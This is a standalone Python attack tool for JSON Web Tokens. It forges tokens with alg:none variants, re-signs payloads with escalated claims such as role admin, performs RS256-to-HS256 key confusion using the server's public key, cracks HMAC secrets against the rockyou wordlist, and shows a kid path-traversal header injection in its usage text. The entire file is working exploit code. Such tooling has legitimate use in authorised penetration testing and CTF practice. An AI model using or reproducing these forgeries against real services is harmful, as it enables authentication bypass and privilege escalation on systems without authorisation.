#!/usr/bin/env python3
"""JWT without jwt_tool. Stdlib only (HS*, none, key confusion, cracking).

    python3 jwt_forge.py decode  <token>
    python3 jwt_forge.py none    <token> '{"role":"admin"}'             # alg:none variants
    python3 jwt_forge.py sign    <token> '{"role":"admin"}' -k secret   # re-sign HS256 with a known secret
    python3 jwt_forge.py confuse <token> '{"role":"admin"}' -p pub.pem  # RS256 -> HS256, HMAC key = public key bytes
    python3 jwt_forge.py crack   <token> -w ~/SecLists/Passwords/Leaked-Databases/rockyou.txt
    python3 jwt_forge.py sign    <token> '{}' -k secret --header '{"kid":"../../dev/null"}'

The JSON argument is MERGED into the existing payload ('{}' = keep as is).
"""
import argparse
import base64
import hashlib
import hmac
import json
import sys

HASH = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def b64d(s):
    return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))


def b64e(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def enc(obj):
    return b64e(json.dumps(obj, separators=(",", ":")).encode())


def parse(token):
    h, p, s = token.strip().split(".")
    return json.loads(b64d(h)), json.loads(b64d(p)), s


def sign(header, payload, key, alg="HS256"):
    header = dict(header, alg=alg)
    msg = f"{enc(header)}.{enc(payload)}"
    sig = hmac.new(key, msg.encode(), HASH[alg]).digest()
    return f"{msg}.{b64e(sig)}"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", choices=["decode", "none", "sign", "confuse", "crack"])
    ap.add_argument("token")
    ap.add_argument("claims", nargs="?", default="{}")
    ap.add_argument("-k", "--key")
    ap.add_argument("-p", "--pubkey")
    ap.add_argument("-w", "--wordlist")
    ap.add_argument("-a", "--alg", default="HS256")
    ap.add_argument("--header", default="{}", help="JSON merged into the header (kid, jku, jwk, x5u...)")
    a = ap.parse_args()

    header, payload, sig = parse(a.token)
    if a.mode == "decode":
        print(json.dumps(header, indent=2))
        print(json.dumps(payload, indent=2))
        print("sig:", sig)
        return
    payload.update(json.loads(a.claims))
    header.update(json.loads(a.header))

    if a.mode == "none":
        for alg in ("none", "None", "NONE", "nOnE"):
            h = dict(header, alg=alg)
            print(f"{enc(h)}.{enc(payload)}.")
        return
    if a.mode == "sign":
        key = a.key.encode() if a.key is not None else b""
        print(sign(header, payload, key, a.alg))
        return
    if a.mode == "confuse":
        pem = open(a.pubkey, "rb").read()
        # Servers differ on the exact bytes: try as-is, without trailing newline, and with one.
        for label, key in (("as-is", pem), ("stripped", pem.strip()), ("strip+\\n", pem.strip() + b"\n")):
            print(f"# key = PEM {label}\n{sign(header, payload, key, 'HS256')}")
        return
    if a.mode == "crack":
        h64, p64, _ = a.token.strip().split(".")
        msg = f"{h64}.{p64}".encode()
        want = b64d(sig)
        fn = HASH.get(header.get("alg", "HS256"), hashlib.sha256)
        with open(a.wordlist, "rb") as f:
            for i, line in enumerate(f):
                w = line.rstrip(b"\r\n")
                if hmac.compare_digest(hmac.new(w, msg, fn).digest(), want):
                    print("secret:", w.decode(errors="replace"))
                    return
                if i % 2_000_000 == 0 and i:
                    print(f"... {i} tried", file=sys.stderr)
        print("not found")


if __name__ == "__main__":
    main()
